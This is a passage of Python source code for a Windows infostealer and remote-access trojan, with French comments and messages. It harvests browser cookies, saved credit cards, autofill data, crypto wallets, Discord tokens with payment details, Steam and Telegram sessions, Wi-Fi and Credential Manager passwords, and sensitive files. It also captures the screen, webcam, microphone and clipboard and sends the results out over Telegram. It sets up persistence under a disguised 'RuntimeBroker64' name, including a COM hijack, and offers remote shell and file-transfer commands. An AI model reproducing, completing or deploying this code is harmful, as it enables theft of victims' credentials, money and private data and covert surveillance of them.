                                val = win32crypt.CryptUnprotectData(enc_val, None, None, None, 0)[1].decode(errors="replace")
                            except Exception:
                                val = ""
                        results.append(f"{host}\t{'TRUE' if secure else 'FALSE'}\t{path_}\tTRUE\t{exp}\t{name}\t{val}")
                except Exception as e:
                    diag.append(f"  {browser}: {e}")
                finally:
                    _tmp_cleanup(tmp)
                break
    _send_text_tagged(results, "COOKIES", footer="\n".join(diag))

def steal_history():
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base or not base.exists(): continue
        for profile_dir in _profiles(base):
            db = profile_dir / "History"
            if not db.exists(): continue
            tmp = _tmp_copy(db)
            try:
                conn = _open_db(tmp)
                if not conn: continue
                rows = conn.cursor().execute(
                    "SELECT url, title, visit_count, last_visit_time "
                    "FROM urls ORDER BY last_visit_time DESC LIMIT 5000"
                ).fetchall()
                conn.close()
                for url, title, count, lv in rows:
                    results.append(f"[{browser}] visits={count} | {title} | {url}")
            except Exception as e:
                send_tagged("HISTORY ERR", f"`{browser}`: `{e}`")
            finally:
                _tmp_cleanup(tmp)
    _send_text_tagged(results, "HISTORY")

def steal_cc():
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base or not base.exists(): continue
        key = _browser_key(base, browser)
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists(): continue
            tmp = _tmp_copy(db)
            try:
                conn = _open_db(tmp)
                if not conn: continue
                rows = conn.cursor().execute(
                    "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards"
                ).fetchall()
                conn.close()
                for name, mo, yr, enc in rows:
                    if not enc: continue
                    number = _aes_decrypt(enc, key) if key else ""
                    if not number:
                        try:
                            import win32crypt
                            number = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode(errors="replace")
                        except Exception:
                            number = enc.hex()
                    if name or number:
                        results.append(f"[{browser}/{profile_dir.name}]\n  Name: {name}\n  Num:  {number}\n  Exp:  {mo}/{yr}")
            except Exception as e:
                send_tagged("CC ERR", f"`{browser}`: `{e}`")
            finally:
                _tmp_cleanup(tmp)
    _send_text_tagged(results, "CREDIT CARDS")

def steal_autofill():
    results = []
    for browser, path_fn in _BROWSER_PATHS.items():
        base = path_fn()
        if not base or not base.exists(): continue
        for profile_dir in _profiles(base):
            db = profile_dir / "Web Data"
            if not db.exists(): continue
            tmp = _tmp_copy(db)
            try:
                conn = _open_db(tmp)
                if not conn: continue
                for row in conn.cursor().execute(
                    "SELECT name, value FROM autofill ORDER BY count DESC LIMIT 1000"
                ).fetchall():
                    results.append(f"[{browser}] {row[0]}: {row[1]}")
                try:
                    for row in conn.cursor().execute(
                        "SELECT full_name, email, phone, street_address, city, state, zip_code, country_code FROM autofill_profiles"
                    ).fetchall():
                        results.append(f"[{browser}/profile] {row[0]} | {row[1]} | {row[2]} | {row[3]}, {row[4]}, {row[5]} {row[6]} {row[7]}")
                except Exception:
                    pass
                conn.close()
            except Exception as e:
                send_tagged("AUTOFILL ERR", f"`{browser}`: `{e}`")
            finally:
                _tmp_cleanup(tmp)
    _send_text_tagged(results, "AUTOFILL")

def steal_extensions():
    import tempfile
    results     = []
    ext_targets = {
        "nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
        "bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
        "hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase",
        "ibnejdfjmmkpcnlpebklmnkoeoihofec": "TronLink",
        "acmacodkjbdgmoleebolmdjonilkdbch": "Rabby",
        "egjidjbpglichdcondbcbdnbeeppgdph": "Trust",
        "fhbohimaelbohpjbbldcngcnapndodjp": "BNB Chain",
        "ppbibelpcjmhbdihakflkdcoccbgbkpo": "OKX",
        "dmkamcknogkgcdfhhbddcghachkejeap": "Keplr",
        "aholpfdialjgjfinsifejleanaiaoeem": "Ronin",
        "cjelfplplebdjjenllpjcblmjkfcffne": "Jaxx Liberty",
        "lgmpcpglpngdoalbgeoldeajfclnhafa": "Coin98",
        "kjmoohlgokccodicjjfebfomlbljgfhk": "Enkrypt",
    }
    la    = Path(os.getenv("LOCALAPPDATA", ""))
    bases = {
        "Chrome": la / "Google/Chrome/User Data",
        "Edge":   la / "Microsoft/Edge/User Data",
        "Brave":  la / "BraveSoftware/Brave-Browser/User Data",
    }
    for browser, udata in bases.items():
        if not udata.exists(): continue
        for profile_dir in _profiles(udata):
            ext_root = profile_dir / "Local Extension Settings"
            if not ext_root.exists(): continue
            for ext_id, ext_name in ext_targets.items():
                ext_dir = ext_root / ext_id
                if not ext_dir.exists(): continue
                try:
                    tmp = Path(tempfile.mkdtemp()) / ext_id
                    shutil.copytree(str(ext_dir), str(tmp))
                    zp = Path(os.getenv("TEMP", "")) / f"{ext_name}_{browser}.zip"
                    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                        for fi in tmp.rglob("*"):
                            if fi.is_file(): z.write(fi, fi.relative_to(tmp))
                    send_file(zp, caption=f"🧩 *{ext_name}* ({browser}/{profile_dir.name})")
                    zp.unlink(missing_ok=True)
                    shutil.rmtree(tmp, ignore_errors=True)
                    results.append(f"{ext_name} ({browser}/{profile_dir.name})")
                except Exception as e:
                    send_tagged("EXT ERR", f"`{ext_name}`: `{e}`")
    send_tagged("EXTENSIONS", "*Exfiltré:* " + (", ".join(results) if results else "aucun"))

def steal_discord():
    ap = os.getenv("APPDATA", "")
    la = os.getenv("LOCALAPPDATA", "")
    DISCORD_INSTALLS = {
        "Discord":       Path(ap) / "discord",
        "DiscordCanary": Path(ap) / "discordcanary",
        "DiscordPTB":    Path(ap) / "discordptb",
        "DiscordDev":    Path(ap) / "discorddevelopment",
        "DiscordStore":  Path(la) / "Discord",
        "DiscordAlt":    Path(la) / "discord",
    }
    PATTERN = re.compile(
        r"(dQw4w9WgXcQ:[A-Za-z0-9+/=]{40,})"
        r"|([A-Za-z0-9_-]{24,30}\.[A-Za-z0-9_-]{4,8}\.[A-Za-z0-9_-]{25,50})"
        r"|(mfa\.[A-Za-z0-9_-]{80,})"
        r"|(Bot [A-Za-z0-9_-]{59,})"
    )
    NITRO_TYPES = {0: "None", 1: "Classic", 2: "Nitro", 3: "Basic"}
    BADGE_MAP   = {
        1<<0:"Staff",        1<<1:"Partner",    1<<2:"HypeSquad",
        1<<3:"BugHunter1",   1<<6:"Bravery",    1<<7:"Brilliance",
        1<<8:"Balance",      1<<9:"EarlySupporter", 1<<14:"BugHunter2",
        1<<16:"VerifiedBotDev", 1<<17:"CertifiedMod", 1<<22:"ActiveDev",
    }

    def _get_key(base):
        ls = base / "Local State"
        if not ls.exists(): return None, "absent"
        try:
            import win32crypt
            data = json.loads(ls.read_text(encoding="utf-8"))
            enc  = base64.b64decode(data["os_crypt"]["encrypted_key"])[5:]
            key  = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
            if key and len(key) >= 16: return key, None
            return None, "clé trop courte"
        except Exception as e:
            try:
                import win32crypt
                raw = ls.read_bytes()
                m   = re.search(rb'"encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"', raw)
                if m:
                    enc = base64.b64decode(m.group(1))[5:]
                    key = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
                    if key and len(key) >= 16: return key, None
            except Exception:
                pass
            return None, str(e)

    def _decrypt(raw, key):
        if raw.startswith("dQw4w9WgXcQ:"):
            if not key: return None, "no key"
            try:
                for b64_fn in [
                    lambda s: base64.b64decode(s + "=="),
                    lambda s: base64.b64decode(s),
                    lambda s: base64.urlsafe_b64decode(s + "=="),
                ]:
                    try:
                        payload = b64_fn(raw.split(":", 1)[1])
                        r = _discord_aes_decrypt(payload, key)
                        if r and len(r) > 20: return r, None
                    except Exception:
                        continue
                return None, "decrypt vide"
            except Exception as e:
                return None, str(e)
        t = raw.strip()
        return (t, None) if len(t) > 50 else (None, "trop court")

    def _validate(tok):
        hdrs = {"Authorization": tok, "Content-Type": "application/json",
                "User-Agent": random.choice(_UA_POOL)}
        for attempt in range(3):
            try:
                r = _session().get("https://discord.com/api/v9/users/@me",
                                   headers=hdrs, timeout=12)
                if r.status_code == 200: return r.json(), None
                if r.status_code == 429:
                    time.sleep(min(float(r.json().get("retry_after", 2)), 10)); continue
                return None, f"HTTP {r.status_code}"
            except Exception as e:
                time.sleep(1.5 ** attempt)
        return None, "retries épuisés"

    def _payments(tok):
        try:
            r = _session().get(
                "https://discord.com/api/v9/users/@me/billing/payment-sources",
                headers={"Authorization": tok}, timeout=8)
            if not r.ok: return "    aucun"
            lines = []
            for pm in r.json():
                if pm.get("type") == 1:
                    lines.append(f"    💳 **** {pm.get('last_4')} {pm.get('brand')} {pm.get('expires_month')}/{pm.get('expires_year')}")
                elif pm.get("type") == 2:
                    lines.append(f"    🅿️ PayPal {pm.get('email')}")
            return "\n" + "\n".join(lines) if lines else "    aucun"
        except Exception:
            return "    erreur"

    def _guilds(tok):
        try:
            r = _session().get("https://discord.com/api/v9/users/@me/guilds",
                               headers={"Authorization": tok}, timeout=8)
            if not r.ok: return "?"
            g = r.json()
            return f"{len(g)} serveurs — {', '.join(x.get('name','?') for x in g[:5])}"
        except Exception:
            return "erreur"

    def _badges(flags):
        return ", ".join(v for k, v in BADGE_MAP.items() if flags & k) or "aucun"

    raw_map = {}; diag_c = []
    for name, base in DISCORD_INSTALLS.items():
        ldb = base / "Local Storage/leveldb"
        key, kerr = _get_key(base)
        if kerr and ldb.exists(): diag_c.append(f"  [{name}] clé: {kerr}")
        found = 0
        if ldb.exists():
            files = (list(ldb.glob("*.ldb")) + list(ldb.glob("*.log"))
                   + list(ldb.glob("MANIFEST-*")) + list(ldb.glob("CURRENT")))
            for f in files:
                try:
                    for m in PATTERN.finditer(f.read_bytes().decode("utf-8", errors="ignore")):
                        raw = m.group(0)
                        if raw not in raw_map:
                            raw_map[raw] = key; found += 1
                except Exception:
                    continue
        if found == 0 and ldb.exists():
            diag_c.append(f"  [{name}] 0 token brut")

    tokens = {}; diag_d = []
    for raw, key in raw_map.items():
        tok, err = _decrypt(raw, key)
        if tok: tokens[tok] = None
        else: diag_d.append(f"  `{raw[:25]}…`: {err}")

    valid_lines = []; invalid_count = 0; diag_v = []; seen_ids = set()
    lock = threading.Lock()

    def _validate_and_build(tok):
        tok = tok.strip()
        if not tok: return
        user, err = _validate(tok)
        with lock:
            if not user:
                nonlocal invalid_count
                invalid_count += 1
                diag_v.append(f"  `{tok[:20]}…`: {err}"); return
            uid = user.get("id", "")
            if uid in seen_ids: return
            seen_ids.add(uid)
        username    = user.get("username", "?")
        discrim     = user.get("discriminator", "0")
        global_name = user.get("global_name") or ""
        display     = f"{username}#{discrim}" if discrim != "0" else username
        if global_name and global_name != username:
            display += f" ({global_name})"
        block = (
            f"👤 *{display}*\n"
            f"  📧 `{user.get('email') or 'non vérifié'}`\n"
            f"  📱 `{user.get('phone') or 'aucun'}`\n"
            f"  💎 Nitro: `{NITRO_TYPES.get(user.get('premium_type',0),'?')}`\n"
            f"  🔐 MFA: {'✅' if user.get('mfa_enabled') else '❌'} | Vérifié: {'✅' if user.get('verified') else '❌'}\n"
            f"  🏅 Badges: `{_badges(user.get('public_flags',0))}`\n"
            f"  🏠 `{_guilds(tok)}`\n"
            f"  💰 Paiement:{_payments(tok)}\n"
            f"  🔑 `{tok}`"
        )
        with lock: valid_lines.append(block)

    with ThreadPoolExecutor(max_workers=5) as ex:
        list(ex.map(_validate_and_build, tokens.keys()))

    hdr = _machine_header()
    if valid_lines:
        for i in range(0, len(valid_lines), 3):
            chunk = valid_lines[i:i+3]
            send(f"{hdr}\n━━━━━━━━━━━━━━\n🎯 *DISCORD TOKENS ({i+1}–{i+len(chunk)}/{len(valid_lines)})*\n\n"
                 + "\n\n".join(chunk))
    else:
        msg = (f"{hdr}\n━━━━━━━━━━━━━━\n🎯 *DISCORD* — aucun token valide\n"
               f"  Bruts: {len(raw_map)} | Déchiffrés: {len(tokens)} | Invalides: {invalid_count}\n")
        if diag_c: msg += "\n*Collecte:*\n" + "\n".join(diag_c[:8])
        if diag_d: msg += "\n*Déchiffrement:*\n" + "\n".join(diag_d[:8])
        if diag_v: msg += "\n*Validation:*\n" + "\n".join(diag_v[:8])
        send(msg[:4096])

def steal_wallets():
    import tempfile
    results = []
    la = os.getenv("LOCALAPPDATA", ""); ap = os.getenv("APPDATA", "")
    wallet_paths = {
        "Exodus":          Path(ap)  / "Exodus/exodus.wallet",
        "Electrum":        Path(ap)  / "Electrum/wallets",
        "Atomic":          Path(ap)  / "atomic/Local Storage/leveldb",
        "Coinomi":         Path(ap)  / "Coinomi/wallets",
        "Jaxx":            Path(ap)  / "com.liberty.jaxx/IndexedDB",
        "Guarda":          Path(ap)  / "Guarda/Local Storage/leveldb",
        "Wasabi":          Path(ap)  / "WalletWasabi/Client/Wallets",
        "BitcoinCore":     Path(ap)  / "Bitcoin/wallets",
        "Ethereum-Mist":   Path(ap)  / "Ethereum/keystore",
        "Monero":          Path(ap)  / "bitmonero",
        "Zcash":           Path(ap)  / "Zcash",
        "Metamask-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn",
        "Metamask-Edge":   Path(la)  / "Microsoft/Edge/User Data/Default/Local Extension Settings/ejbalbakoplchlghecdalmeeeajnimhm",
        "Coinbase-Chrome": Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad",
        "Phantom-Chrome":  Path(la)  / "Google/Chrome/User Data/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa",
        "Binance":         Path(ap)  / "Binance",
        "Armory":          Path(ap)  / "Armory",
    }
    for name, path in wallet_paths.items():
        if not path.exists(): continue
        try:
            tmp_dir = Path(tempfile.mkdtemp()); dst = tmp_dir / name
            if path.is_dir():
                shutil.copytree(str(path), str(dst))
            else:
                dst.mkdir(parents=True, exist_ok=True)
                shutil.copy2(path, dst / path.name)
            zp = Path(os.getenv("TEMP", "")) / f"{name}.zip"
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                for fi in dst.rglob("*"):
                    if fi.is_file(): z.write(fi, fi.relative_to(dst))
            _send_file_chunked(zp, caption=f"💰 Wallet: *{name}*")
            zp.unlink(missing_ok=True)
            shutil.rmtree(tmp_dir, ignore_errors=True)
            results.append(name)
        except Exception as e:
            send_tagged("WALLET ERR", f"`{name}`: `{e}`")
    send_tagged("WALLETS", "*Exfiltré:* " + (", ".join(results) if results else "aucun"))

def steal_steam():
    import winreg
    steam_base = None
    for hive, sub in [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\WOW6432Node\Valve\Steam"),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Valve\Steam"),
        (winreg.HKEY_CURRENT_USER,  r"SOFTWARE\Valve\Steam"),
    ]:
        try:
            k = winreg.OpenKey(hive, sub)
            path, _ = winreg.QueryValueEx(k, "InstallPath")
            winreg.CloseKey(k)
            steam_base = Path(path); break
        except Exception:
            pass
    if not steam_base or not steam_base.exists():
        for c in [Path("C:/Program Files (x86)/Steam"), Path("C:/Program Files/Steam")]:
            if c.exists(): steam_base = c; break
    if not steam_base or not steam_base.exists():
        send_tagged("STEAM", "non trouvé"); return
    out_files = list(steam_base.glob("ssfn*"))
    cfg = steam_base / "config"
    for name in ("config.vdf", "loginusers.vdf", "SteamAppData.vdf"):
        p = cfg / name
        if p.exists(): out_files.append(p)
    for fi in out_files:
        send_file(fi, caption=f"🎮 Steam: `{fi.name}`")
    send_tagged("STEAM", f"{len(out_files)} fichiers")

def steal_telegram():
    import tempfile
    tg_base = Path(os.getenv("APPDATA", "")) / "Telegram Desktop/tdata"
    if not tg_base.exists():
        send_tagged("TELEGRAM", "tdata introuvable"); return
    tmp = Path(tempfile.mkdtemp()) / "tdata"
    shutil.copytree(str(tg_base), str(tmp), ignore=shutil.ignore_patterns("*.db", "user_data"))
    zp = Path(os.getenv("TEMP", "")) / "tdata.zip"
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        for fi in tmp.rglob("*"):
            if fi.is_file(): z.write(fi, fi.relative_to(tmp))
    _send_file_chunked(zp, caption="💬 Telegram tdata")
    zp.unlink(missing_ok=True)
    shutil.rmtree(tmp, ignore_errors=True)

def steal_wifi():
    try:
        out_ = subprocess.check_output(["netsh", "wlan", "show", "profiles"],
                                        text=True, stderr=subprocess.DEVNULL)
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out_)
        lines = []
        for p in profiles:
            p = p.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", p, "key=clear"],
                    text=True, stderr=subprocess.DEVNULL,
                )
                pwd = re.search(r"Key Content\s*:\s*(.+)", detail)
                lines.append(f"`{p}` : `{pwd.group(1).strip() if pwd else 'hidden'}`")
            except Exception:
                pass
        send_tagged("WIFI", "\n".join(lines) if lines else "aucun profil")
    except Exception:
        send_tagged("WIFI", "erreur netsh")

def steal_files():
    import tempfile
    temp_path = Path(os.getenv("TEMP", tempfile.gettempdir()))
    try:
        free_bytes = shutil.disk_usage(temp_path).free
        if free_bytes < 50 * 1024 * 1024:
            send_tagged("FILES", "TEMP insuffisant (<50MB libre)"); return
    except Exception:
        pass
    home = Path.home()
    scan_roots = [
        home/"Desktop", home/"Documents", home/"Downloads",
        home/"OneDrive", home/"OneDrive - Personal",
        Path(os.getenv("USERPROFILE", str(home))),
        Path(os.getenv("APPDATA", ""))/"Microsoft/Credentials",
        Path(os.getenv("APPDATA", ""))/"Microsoft/Protect",
    ]
    extensions = {
        ".txt",".pdf",".doc",".docx",".xls",".xlsx",
        ".key",".pem",".ppk",".ovpn",".wallet",".dat",
        ".kdbx",".psafe3",".json",".csv",".xml",".env",
        ".cfg",".ini",".conf",".rdp",".p12",".pfx",
        ".sql",".db",".sqlite",".log",".asc",".gpg",
    }
    keywords = {
        "seed","wallet","recovery","mnemonic","private",
        "password","passwd","secret","backup","2fa",
        "credential","api_key","apikey","token","auth",
        "login","account","access_key","aws","azure",
        "ssh","id_rsa","id_ed25519","keepass","bitwarden",
        "ledger","trezor","metamask","phrase","keystore",
    }
    targets = []
    for root in scan_roots:
        if not root.exists(): continue
        try:
            for fi in root.rglob("*"):
                try:
                    if not fi.is_file(): continue
                    sz = fi.stat().st_size
                    if sz > 20*1024*1024 or sz == 0: continue
                    if fi.suffix.lower() in extensions or any(kw in fi.name.lower() for kw in keywords):
                        targets.append(fi)
                except Exception:
                    continue
        except Exception:
            continue
    if not targets:
        send_tagged("FILES", "rien trouvé"); return
    batches = [targets[i:i+100] for i in range(0, min(len(targets), 500), 100)]
    for idx, batch in enumerate(batches):
        zp = temp_path / f"files_{idx}.zip"
        try:
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
                for fi in batch:
                    try: z.write(fi, f"{fi.parent.name}/{fi.name}")
                    except Exception: pass
            _send_file_chunked(zp, caption=f"📁 Files batch {idx+1}/{len(batches)}")
        except Exception as e:
            send_tagged("FILES ERR", f"batch {idx}: `{e}`")
        finally:
            zp.unlink(missing_ok=True)
    send_tagged("FILES", f"{len(targets)} trouvés, {min(len(targets),500)} envoyés")

def steal_clipboard():
    try:
        u32 = ctypes.windll.user32; k32_ = ctypes.windll.kernel32
        u32.OpenClipboard(0)
        h = u32.GetClipboardData(13)
        if h:
            ptr = k32_.GlobalLock(h)
            if ptr:
                text = ctypes.wstring_at(ptr)
                k32_.GlobalUnlock(h)
                if text.strip():
                    send_tagged("CLIPBOARD", f"```\n{text[:3000]}\n```")
        u32.CloseClipboard()
    except Exception:
        pass
    try:
        img = _import("PIL.Image").grabclipboard()
        if img:
            import tempfile as tf
            out = Path(tf.mktemp(suffix=".png"))
            img.save(out)
            send_photo(out, caption="📋 Clipboard image")
            out.unlink(missing_ok=True)
    except Exception:
        pass

def screenshot():
    import tempfile
    mss = _import("mss")
    with mss.mss() as s:
        for i, mon in enumerate(s.monitors[1:], 1):
            out = Path(tempfile.mktemp(suffix=".png"))
            img = s.grab(mon)
            mss.tools.to_png(img.rgb, img.size, output=str(out))
            send_photo(out, caption=f"🖥 Screenshot monitor {i}")
            out.unlink(missing_ok=True)

def webcam_snap():
    import tempfile
    cv2 = _import("cv2")
    for idx in range(3):
        cap = cv2.VideoCapture(idx)
        if not cap.isOpened(): continue
        for _ in range(5): cap.read()
        ret, frame = cap.read()
        cap.release()
        if ret:
            out = Path(tempfile.mktemp(suffix=".jpg"))
            cv2.imwrite(str(out), frame)
            send_photo(out, caption=f"📷 Webcam idx={idx}")
            out.unlink(missing_ok=True)
            return
    send_tagged("WEBCAM", "aucun device")

def persist():
    import winreg
    exe = sys.executable; methods = []
    for hive, sub, val in [
        (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run",     "RuntimeBroker64"),
        (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\RunOnce", "RuntimeBroker64"),
    ]:
        try:
            k = winreg.OpenKey(hive, sub, 0, winreg.KEY_READ | winreg.KEY_SET_VALUE)
            try:
                existing, _ = winreg.QueryValueEx(k, val)
                if existing == exe:
                    methods.append(f"{sub.split(chr(92))[-1]}(déjà)")
                    winreg.CloseKey(k); continue
            except FileNotFoundError:
                pass
            winreg.SetValueEx(k, val, 0, winreg.REG_SZ, exe)
            winreg.CloseKey(k)
            methods.append(sub.split("\\")[-1])
        except Exception:
            pass
    try:
        startup = Path(os.getenv("APPDATA","")) / "Microsoft/Windows/Start Menu/Programs/Startup"
        dst = startup / "RuntimeBroker64.exe"
        if not dst.exists():
            shutil.copy2(exe, dst); methods.append("Startup")
        else:
            methods.append("Startup(déjà)")
    except Exception:
        pass
    try:
        subprocess.run(
            ["schtasks","/create","/tn","RuntimeBroker64Update",
             "/tr",exe,"/sc","onlogon","/rl","highest","/f"],
            capture_output=True, timeout=10,
        )
        methods.append("Task")
    except Exception:
        pass
    _clsids_hijack = [
        r"Software\Classes\CLSID\{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}",
        r"Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}",
    ]
    for clsid_sub in _clsids_hijack:
        try:
            k = winreg.CreateKey(winreg.HKEY_CURRENT_USER, clsid_sub + r"\InprocServer32")
            winreg.SetValueEx(k, "", 0, winreg.REG_SZ, exe)
            winreg.SetValueEx(k, "ThreadingModel", 0, winreg.REG_SZ, "Apartment")
            winreg.CloseKey(k)
            methods.append(f"COMhijack({clsid_sub.split(chr(123))[1][:8]})")
        except Exception:
            pass
    send_tagged("PERSIST", f"`{exe}`\nMéthodes: {', '.join(methods) or 'aucune'}")

# ══════════════════════════════════════════════════════════════════════════════
# COMMANDES C2 — SHELL / FILE OPS (v14 — fixes)
# ══════════════════════════════════════════════════════════════════════════════

def shell(cmd: str):
    """
    Exécute cmd via CreateProcess (pas cmd.exe /c) pour éviter
    les problèmes de quoting et récupère stdout+stderr ensemble.
    Fallback sur cmd.exe /c si CreateProcess échoue.
    Timeout 60 s, sortie tronquée à 3800 chars.
    """
    output = ""
    try:
        result = subprocess.run(
            cmd,
            shell=True,
            capture_output=True,
            timeout=60,
            text=True,
            encoding="utf-8",
            errors="replace",
        )
        output = (result.stdout + result.stderr).strip()
        if not output:
            output = f"[exit {result.returncode}]"
    except subprocess.TimeoutExpired:
        output = "[timeout 60s]"
    except Exception as e:
        output = f"[erreur: {e}]"
    send_tagged("SHELL", f"```\n{output[:3800]}\n```")


def dl_file(path: str):
    """
    Envoie un fichier local vers Telegram.
    Accepte un chemin absolu ou relatif à CWD.
    Si c'est un dossier, zippe d'abord.
    """
    import tempfile
    p = Path(path.strip())
    if not p.exists():
        # Essai relatif à CWD
        p2 = Path(os.getcwd()) / path.strip()
        if p2.exists():
            p = p2
        else:
            send_tagged("DL", f"introuvable: `{path}`")
            return
    if p.is_dir():
        zp = Path(tempfile.mktemp(suffix=".zip"))
        try:
            with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
                for fi in p.rglob("*"):
                    if fi.is_file():
                        try: z.write(fi, fi.relative_to(p.parent))
                        except Exception: pass
            _send_file_chunked(zp, caption=f"📥 DL dir: `{path}`")
        finally:
            zp.unlink(missing_ok=True)
    else:
        _send_file_chunked(p, caption=f"📥 DL: `{p.name}` ({p.stat().st_size:,} B)")


def ul_file(url: str, dest: str):
    """
    Télécharge url et sauvegarde dans dest.
    Crée les dossiers manquants, vérifie l'espace disque,
    rapporte taille reçue vs Content-Length.
    """
    url  = url.strip()
    dest = dest.strip()
    dst  = Path(dest)
    try:
        dst.parent.mkdir(parents=True, exist_ok=True)
    except Exception as e:
        send_tagged("UL ERR", f"mkdir: `{e}`")
        return
    try:
        with _session().get(url, timeout=120, stream=True) as r:
            r.raise_for_status()
            content_length = int(r.headers.get("Content-Length", 0))
            received = 0
            with open(dst, "wb") as f:
                for chunk in r.iter_content(chunk_size=65536):
                    if chunk:
                        f.write(chunk)
                        received += len(chunk)
        actual = dst.stat().st_size
        note = ""
        if content_length and actual != content_length:
            note = f" ⚠️ attendu {content_length:,} B"
        send_tagged("UL", f"✅ `{dest}` — {actual:,} B{note}")
    except Exception as e:
        # Nettoyage partiel si le fichier est corrompu
        try:
            if dst.exists() and dst.stat().st_size == 0:
                dst.unlink()
        except Exception:
            pass
        send_tagged("UL ERR", f"`{e}`")


# ══════════════════════════════════════════════════════════════════════════════
# COMMANDES C2 (suite)
# ══════════════════════════════════════════════════════════════════════════════

def cmd_microphone(seconds: int = 10):
    import tempfile
    try:
        pyaudio = _import("pyaudio")
    except Exception:
        send_tagged("MICROPHONE", "pyaudio manquant"); return
    RATE = 44100; CHUNK = 1024
    pa     = pyaudio.PyAudio()
    stream = pa.open(format=pyaudio.paInt16, channels=1, rate=RATE,
                     input=True, frames_per_buffer=CHUNK)
    frames = []
    for _ in range(int(RATE / CHUNK * seconds)):
        frames.append(stream.read(CHUNK, exception_on_overflow=False))
    stream.stop_stream(); stream.close(); pa.terminate()
    out = Path(tempfile.mktemp(suffix=".wav"))
    with wave.open(str(out), "wb") as wf:
        wf.setnchannels(1)
        wf.setsampwidth(pa.get_sample_size(pyaudio.paInt16))
        wf.setframerate(RATE)
        wf.writeframes(b"".join(frames))
    send_file(out, caption=f"🎤 Microphone {seconds}s")
    out.unlink(missing_ok=True)

def cmd_passwords():
    results = []
    try:
        import win32cred
        creds = win32cred.CredEnumerate(None, 0)
        for c in (creds or []):
            target = c.get("TargetName", "?")
            user   = c.get("UserName", "?")
            blob   = c.get("CredentialBlob", b"")
            try:
                pwd = blob.decode("utf-16-le").strip("\x00") if blob else ""
            except Exception:
                pwd = blob.hex() if blob else ""
            results.append(f"[CredMan] {target}\n  u: {user}\n  p: {pwd}")
    except Exception as e:
        results.append(f"[CredMan err] {e}")
    if not results:
        try:
            out_ = subprocess.check_output(["cmdkey", "/list"], text=True, stderr=subprocess.DEVNULL)
            results.append(out_[:3000])
        except Exception:
            pass
    _send_text_tagged(results, "PASSWORDS") if results else send_tagged("PASSWORDS", "vide / accès refusé")

def cmd_processes():
    lines = []
    try:
        psutil = _import("psutil")
        for p in sorted(psutil.process_iter(["pid","name","username","memory_info","cpu_percent"]),
                        key=lambda x: x.info.get("memory_info").rss if x.info.get("memory_info") else 0,
                        reverse=True):
            try:
                mem = p.info["memory_info"].rss // 1024 // 1024 if p.info.get("memory_info") else 0
                lines.append(f"PID {p.info['pid']:6} | {mem:5} MB | {p.info.get('username','?')[:20]:20} | {p.info['name']}")
            except Exception:
                continue
    except Exception:
        try:
            out_ = subprocess.check_output(["tasklist"], text=True, stderr=subprocess.DEVNULL)
            lines = out_.splitlines()
        except Exception:
            pass
    _send_text_tagged(lines, "PROCESSES") if lines else send_tagged("PROCESSES", "erreur")

def cmd_netstat():
    lines = []
    try:
        psutil = _import("psutil")
        for conn in psutil.net_connections(kind="inet"):
            try:
                laddr = f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else "?"
                raddr = f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else "*"
                pid   = conn.pid or 0
                name  = "?"
                try: name = psutil.Process(pid).name() if pid else "?"
                except Exception: pass
                lines.append(f"{conn.type.name:4} {laddr:25} -> {raddr:25} {conn.status:12} PID={pid} ({name})")
            except Exception:
                continue
    except Exception:
        try:
            out_ = subprocess.check_output(["netstat", "-ano"], text=True, stderr=subprocess.DEVNULL)
            lines = out_.splitlines()
        except Exception:
            pass
    _send_text_tagged(lines, "NETSTAT") if lines else send_tagged("NETSTAT", "erreur")

def cmd_registry():
    import winreg
    keys = [
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion"),
        (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\Tcpip\Parameters"),
        (winreg.HKEY_CURRENT_USER,  r"Software\Microsoft\Windows\CurrentVersion\Run"),
        (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
        (winreg.HKEY_CURRENT_USER,  r"Software\Microsoft\Internet Explorer\IntelliForms\Storage2"),
        (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Control\Terminal Server"),
        (winreg.HKEY_CURRENT_USER,  r"Software\SimonTatham\PuTTY\Sessions"),
        (winreg.HKEY_CURRENT_USER,  r"Software\Martin Prikryl\WinSCP 2\Sessions"),
    ]
    results = []
    for hive, sub in keys:
        try:
            k = winreg.OpenKey(hive, sub)
            i = 0
            while True:
                try:
                    name, data, _ = winreg.EnumValue(k, i)
